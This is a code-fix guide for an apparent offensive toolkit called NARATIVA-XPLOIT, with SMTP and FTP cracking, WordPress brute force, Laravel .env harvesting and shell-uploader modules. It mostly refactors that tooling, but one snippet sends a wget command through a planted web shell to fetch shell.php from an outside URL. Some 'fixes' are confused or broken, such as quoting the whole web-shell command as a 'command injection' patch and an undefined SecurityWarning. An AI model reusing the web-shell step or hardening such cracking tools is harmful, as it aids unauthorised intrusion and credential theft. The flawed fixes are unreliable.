# QUICK FIX GUIDE - NARATIVA-XPLOIT
**Panduan Cepat Perbaikan Bug Critical**

---

## 🚨 CRITICAL FIXES (HARUS SEGERA!)

### 1. Fix Hardcoded Credentials (smtp_cracker.py:17)
**Problem:**
```python
email = "narativa-xploit@gmail.com"  # HARDCODED!
```

**Solution:**
```python
import os
from dotenv import load_dotenv

load_dotenv()
email = os.getenv('SMTP_TEST_EMAIL', 'test@example.com')
```

**File .env:**
```
SMTP_TEST_EMAIL=your-email@example.com
```

---

### 2. Fix Undefined Variable (laravel_env.py:22)
**Problem:**
```python
# Line 22: env_url is not defined!
response = requests.get(env_url, timeout=10)
```

**Solution:**
```python
# Line 15-16: Call the function properly
result = is_valid_domain(site, ext)
if result:
    env_url = result
    response = requests.get(env_url, timeout=10, verify=False)
else:
    print(f"[!] Invalid domain: {site}")
    return
```

---

### 3. Add Missing Import (laravel_env.py)
**Problem:**
```python
# Using 're' module but not imported
match = re.findall(pattern, text)
```

**Solution:**
```python
import re  # Add at top of file
import os
import sys
import requests
```

---

### 4. Fix Python 2 Syntax (smtp_cracker.py)
**Problem:**
```python
except Exception,e:  # Python 2 syntax
    print "Error"     # Python 2 print
```

**Solution:**
```python
except Exception as e:  # Python 3 syntax
    print(f"Error: {e}")  # Python 3 print with f-string
```

---

### 5. Fix Command Injection (shell_uploader.py)
**Problem:**
```python
# Direct command construction - DANGEROUS!
cmd = f"wget {url} -O shell.php"
requests.get(f"{shell}?cmd={cmd}")
```

**Solution:**
```python
import shlex
from urllib.parse import quote

# Sanitize input
safe_url = quote(url, safe='')
safe_cmd = shlex.quote(f"wget {safe_url} -O shell.php")

# Better: don't use command injection at all!
# Use proper file upload methods
```

---

### 6. Fix Bare Except Clauses
**Problem:**
```python
try:
    response = requests.get(url)
except:  # BAD! Catches everything including Ctrl+C
    pass
```

**Solution:**
```python
import logging

logger = logging.getLogger(__name__)

try:
    response = requests.get(url, timeout=10)
except requests.RequestException as e:
    logger.error(f"Request failed for {url}: {e}")
    return None
except Exception as e:
    logger.exception(f"Unexpected error: {e}")
    raise
```

---

### 7. Fix Race Condition in File Writing
**Problem:**
```python
# Multiple threads writing to same file
def check_ftp(password):
    with open('results.txt', 'a') as f:
        f.write(password + '\n')  # NOT THREAD-SAFE!
```

**Solution:**
```python
import threading
from queue import Queue

file_lock = threading.Lock()
results_queue = Queue()

def check_ftp(password):
    # Add to queue instead of direct write
    results_queue.put(password)

def result_writer():
    """Dedicated thread for writing results"""
    while True:
        password = results_queue.get()
        if password is None:
            break
        with file_lock:
            with open('results.txt', 'a') as f:
                f.write(password + '\n')
        results_queue.task_done()

# Start writer thread
writer = threading.Thread(target=result_writer, daemon=True)
writer.start()
```

---

### 8. Fix SSL Verification
**Problem:**
```python
import requests
requests.packages.urllib3.disable_warnings()  # DANGEROUS!
response = requests.get(url, verify=False)    # NO SSL CHECK!
```

**Solution:**
```python
import requests
import urllib3
from requests.adapters import HTTPAdapter
from requests.packages.urllib3.util.retry import Retry

# Create session with proper configuration
session = requests.Session()

# Optional: Add retry strategy
retry = Retry(total=3, backoff_factor=1)
adapter = HTTPAdapter(max_retries=retry)
session.mount('http://', adapter)
session.mount('https://', adapter)

# Option 1: Verify with system CA bundle (RECOMMENDED)
response = session.get(url, verify=True, timeout=10)

# Option 2: Use custom CA bundle
response = session.get(url, verify='/path/to/ca-bundle.crt', timeout=10)

# Option 3: Only if ABSOLUTELY necessary (testing only!)
# Add warning for user
import warnings
warnings.warn("SSL verification disabled - use only for testing!",
              SecurityWarning)
response = session.get(url, verify=False, timeout=10)
```

---

### 9. Fix Socket Resource Leak
**Problem:**
```python
s = socket.socket()
if s.connect_ex((host, 21)) == 0:
    # Success - but socket never closed!
    return True
```

**Solution:**
```python
import socket
from contextlib import closing

def check_port(host, port):
    """Check if port is open"""
    try:
        with closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as s:
            s.settimeout(5)
            result = s.connect_ex((host, port))
            return result == 0
    except socket.error as e:
        logger.error(f"Socket error for {host}:{port} - {e}")
        return False
```

---

### 10. Fix Threading Issues
**Problem:**
```python
# Creating unlimited threads
for password in passwords:
    t = threading.Thread(target=check, args=(password,))
    t.start()
    time.sleep(0.1)  # Artificial delay
```

**Solution:**
```python
from concurrent.futures import ThreadPoolExecutor, as_completed
import logging

logger = logging.getLogger(__name__)

def check_password(password):
    """Check single password"""
    try:
        # Your check logic here
        return password, True
    except Exception as e:
        logger.error(f"Error checking {password}: {e}")
        return password, False

def check_passwords_concurrent(passwords, max_workers=10):
    """Check passwords with thread pool"""
    results = []

    with ThreadPoolExecutor(max_workers=max_workers) as executor:
        # Submit all tasks
        future_to_password = {
            executor.submit(check_password, pwd): pwd
            for pwd in passwords
        }

        # Process completed tasks
        for future in as_completed(future_to_password):
            password = future_to_password[future]
            try:
                pwd, success = future.result(timeout=30)
                if success:
                    results.append(pwd)
                    logger.info(f"Success: {pwd}")
            except Exception as e:
                logger.error(f"Failed for {password}: {e}")

    return results
```

---

## 🛠️ SETUP LOGGING FRAMEWORK

### Create logger.py
```python
import logging
import sys
from pathlib import Path

def setup_logger(name='narativa-xploit', level=logging.INFO):
    """Setup centralized logging"""

    # Create logger
    logger = logging.getLogger(name)
    logger.setLevel(level)

    # Create logs directory
    log_dir = Path('output/logs')
    log_dir.mkdir(parents=True, exist_ok=True)

    # File handler
    file_handler = logging.FileHandler(
        log_dir / 'narativa-xploit.log',
        encoding='utf-8'
    )
    file_handler.setLevel(logging.DEBUG)

    # Console handler
    console_handler = logging.StreamHandler(sys.stdout)
    console_handler.setLevel(logging.INFO)

    # Formatter
    formatter = logging.Formatter(
        '%(asctime)s - %(name)s - %(levelname)s - %(message)s',
        datefmt='%Y-%m-%d %H:%M:%S'
    )
    file_handler.setFormatter(formatter)
    console_handler.setFormatter(formatter)

    # Add handlers
    logger.addHandler(file_handler)
    logger.addHandler(console_handler)

    return logger

# Usage in modules
logger = setup_logger()
```

---

## ⚙️ CREATE CONFIGURATION MANAGEMENT

### Create config.py
```python
import os
import json
from pathlib import Path
from typing import Dict, Any

class Config:
    """Centralized configuration management"""

    def __init__(self, config_file='config/settings.json'):
        self.config_file = Path(config_file)
        self.config = self._load_config()

    def _load_config(self) -> Dict[str, Any]:
        """Load configuration from file"""
        if self.config_file.exists():
            with open(self.config_file, 'r') as f:
                return json.load(f)
        return self._default_config()

    def _default_config(self) -> Dict[str, Any]:
        """Default configuration"""
        return {
            'network': {
                'timeout': 10,
                'verify_ssl': True,
                'max_retries': 3,
                'user_agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'
            },
            'threading': {
                'max_workers': 10,
                'queue_size': 1000
            },
            'paths': {
                'output_dir': 'output',
                'results_dir': 'output/results',
                'logs_dir': 'output/logs',
                'wordlists_dir': 'payloads/wordlists'
            },
            'security': {
                'require_consent': True,
                'rate_limit': 1.0,  # seconds between requests
                'audit_log': True
            }
        }

    def get(self, key: str, default=None):
        """Get configuration value"""
        keys = key.split('.')
        value = self.config
        for k in keys:
            value = value.get(k, default)
            if value is None:
                return default
        return value

    def save(self):
        """Save configuration to file"""
        self.config_file.parent.mkdir(parents=True, exist_ok=True)
        with open(self.config_file, 'w') as f:
            json.dump(self.config, f, indent=2)

# Usage
config = Config()
timeout = config.get('network.timeout', 10)
```

---

## 📝 CREATE settings.json

```json
{
  "network": {
    "timeout": 10,
    "verify_ssl": true,
    "max_retries": 3,
    "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
  },
  "threading": {
    "max_workers": 10,
    "queue_size": 1000
  },
  "paths": {
    "output_dir": "output",
    "results_dir": "output/results",
    "logs_dir": "output/logs",
    "wordlists_dir": "payloads/wordlists"
  },
  "security": {
    "require_consent": true,
    "rate_limit": 1.0,
    "audit_log": true,
    "max_password_length": 100,
    "allowed_protocols": ["http", "https"]
  },
  "modules": {
    "cms_detector": {
      "enabled": true,
      "timeout": 10
    },
    "sqli_scanner": {
      "enabled": true,
      "timeout": 10
    },
    "wordpress_bf": {
      "enabled": true,
      "max_attempts": 100
    }
  }
}
```

---

## 🔐 SETUP ENVIRONMENT VARIABLES

### Create .env
```bash
# SMTP Configuration
SMTP_TEST_EMAIL=test@example.com
SMTP_TEST_PASSWORD=dummy_password

# API Keys (if needed)
API_KEY=your_api_key_here

# Security
REQUIRE_CONSENT=true
ENABLE_AUDIT_LOG=true

# Paths
CONFIG_PATH=config/settings.json
CERT_PATH=config/cert.pem
KEY_PATH=config/key.pem
```

### Create .env.example
```bash
# Copy this to .env and fill in your values

# SMTP Configuration
SMTP_TEST_EMAIL=
SMTP_TEST_PASSWORD=

# API Keys
API_KEY=

# Security
REQUIRE_CONSENT=true
ENABLE_AUDIT_LOG=true
```

---

## 🧪 ADD INPUT VALIDATION

### Create validators.py
```python
import re
from urllib.parse import urlparse
from typing import Optional

class InputValidator:
    """Input validation utilities"""

    @staticmethod
    def validate_url(url: str) -> Optional[str]:
        """Validate and normalize URL"""
        try:
            result = urlparse(url)
            if not all([result.scheme, result.netloc]):
                return None
            if result.scheme not in ['http', 'https']:
                return None
            return url
        except Exception:
            return None

    @staticmethod
    def validate_domain(domain: str) -> bool:
        """Validate domain name"""
        pattern = r'^(?:[a-zA-Z0-9](?:[a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,}$'
        return bool(re.match(pattern, domain))

    @staticmethod
    def sanitize_filename(filename: str) -> str:
        """Sanitize filename to prevent path traversal"""
        # Remove path separators and null bytes
        filename = filename.replace('/', '').replace('\\', '')
        filename = filename.replace('\0', '')
        # Remove leading dots
        filename = filename.lstrip('.')
        # Limit length
        filename = filename[:255]
        return filename

    @staticmethod
    def validate_password(password: str, max_length: int = 100) -> bool:
        """Validate password input"""
        if not password or len(password) > max_length:
            return False
        # Check for null bytes or control characters
        if '\0' in password or any(ord(c) < 32 for c in password):
            return False
        return True

# Usage
validator = InputValidator()
if validator.validate_url(user_input):
    # Process URL
    pass
```

---

## 📊 ADD PROGRESS TRACKING

### Create progress.py
```python
from tqdm import tqdm
import logging

logger = logging.getLogger(__name__)

class ProgressTracker:
    """Track progress with visual feedback"""

    def __init__(self, total: int, desc: str = "Processing"):
        self.total = total
        self.desc = desc
        self.pbar = None

    def __enter__(self):
        self.pbar = tqdm(total=self.total, desc=self.desc,
                        unit='item', ncols=100)
        return self

    def __exit__(self, exc_type, exc_val, exc_tb):
        if self.pbar:
            self.pbar.close()

    def update(self, n: int = 1, status: str = None):
        """Update progress"""
        if self.pbar:
            self.pbar.update(n)
            if status:
                self.pbar.set_postfix_str(status)

    def success(self, message: str):
        """Log success"""
        logger.info(message)
        if self.pbar:
            self.pbar.write(f"✓ {message}")

    def error(self, message: str):
        """Log error"""
        logger.error(message)
        if self.pbar:
            self.pbar.write(f"✗ {message}")

# Usage
with ProgressTracker(len(urls), "Scanning URLs") as progress:
    for url in urls:
        result = scan_url(url)
        if result:
            progress.success(f"Found: {url}")
        progress.update()
```

---

## 🔒 ADD SECURITY CHECKS

### Create security.py
```python
import sys
import logging
from typing import Callable

logger = logging.getLogger(__name__)

def require_consent(func: Callable) -> Callable:
    """Decorator to require user consent"""
    def wrapper(*args, **kwargs):
        print("\n" + "="*60)
        print("⚠️  SECURITY WARNING")
        print("="*60)
        print("This tool is for AUTHORIZED testing only!")
        print("Unauthorized access to computer systems is illegal.")
        print("="*60)

        consent = input("\nDo you have authorization to test the target? (yes/no): ")

        if consent.lower() != 'yes':
            logger.warning("User did not provide consent - operation cancelled")
            print("\n[!] Operation cancelled. Only test systems you own or have permission to test.")
            sys.exit(0)

        logger.info("User provided consent to proceed")
        return func(*args, **kwargs)

    return wrapper

def rate_limit(delay: float = 1.0):
    """Decorator to add rate limiting"""
    import time
    last_call = [0.0]

    def decorator(func: Callable) -> Callable:
        def wrapper(*args, **kwargs):
            elapsed = time.time() - last_call[0]
            if elapsed < delay:
                time.sleep(delay - elapsed)
            result = func(*args, **kwargs)
            last_call[0] = time.time()
            return result
        return wrapper
    return decorator

# Usage
@require_consent
@rate_limit(delay=1.0)
def scan_target(url):
    """Scan target with security checks"""
    # Your scan logic here
    pass
```

---

## 📖 UPDATED requirements.txt

```txt
# Core dependencies
requests>=2.28.0
colorama>=0.4.6
pytz>=2023.3

# Security
cryptography>=38.0.0
python-dotenv>=0.21.0

# Data validation
pydantic>=1.10.0

# Logging and output
loguru>=0.6.0
tqdm>=4.64.0

# CLI
click>=8.1.0

# Testing (development)
pytest>=7.2.0
pytest-cov>=4.0.0
black>=23.0.0
flake8>=6.0.0
bandit>=1.7.4
```

---

## ✅ TESTING YOUR FIXES

### Create simple test
```python
import pytest
from modules.utils import validators

def test_url_validation():
    """Test URL validation"""
    validator = validators.InputValidator()

    # Valid URLs
    assert validator.validate_url("https://example.com")
    assert validator.validate_url("http://test.com/path")

    # Invalid URLs
    assert validator.validate_url("not-a-url") is None
    assert validator.validate_url("ftp://invalid.com") is None
    assert validator.validate_url("") is None

def test_filename_sanitization():
    """Test filename sanitization"""
    validator = validators.InputValidator()

    # Path traversal attempts
    assert '..' not in validator.sanitize_filename('../etc/passwd')
    assert '/' not in validator.sanitize_filename('path/to/file')
    assert '\\' not in validator.sanitize_filename('path\\to\\file')

# Run with: pytest test_fixes.py -v
```

---

## 🎯 PRIORITY CHECKLIST

- [ ] Remove hardcoded credentials
- [ ] Fix undefined variables
- [ ] Add missing imports
- [ ] Fix Python 2 syntax
- [ ] Patch command injection
- [ ] Replace bare except clauses
- [ ] Fix race conditions
- [ ] Enable SSL verification
- [ ] Fix socket leaks
- [ ] Implement thread pools
- [ ] Add logging framework
- [ ] Create config management
- [ ] Add input validation
- [ ] Implement rate limiting
- [ ] Add consent mechanism
- [ ] Create tests

---

**Remember:** Test each fix in isolated environment before deploying!
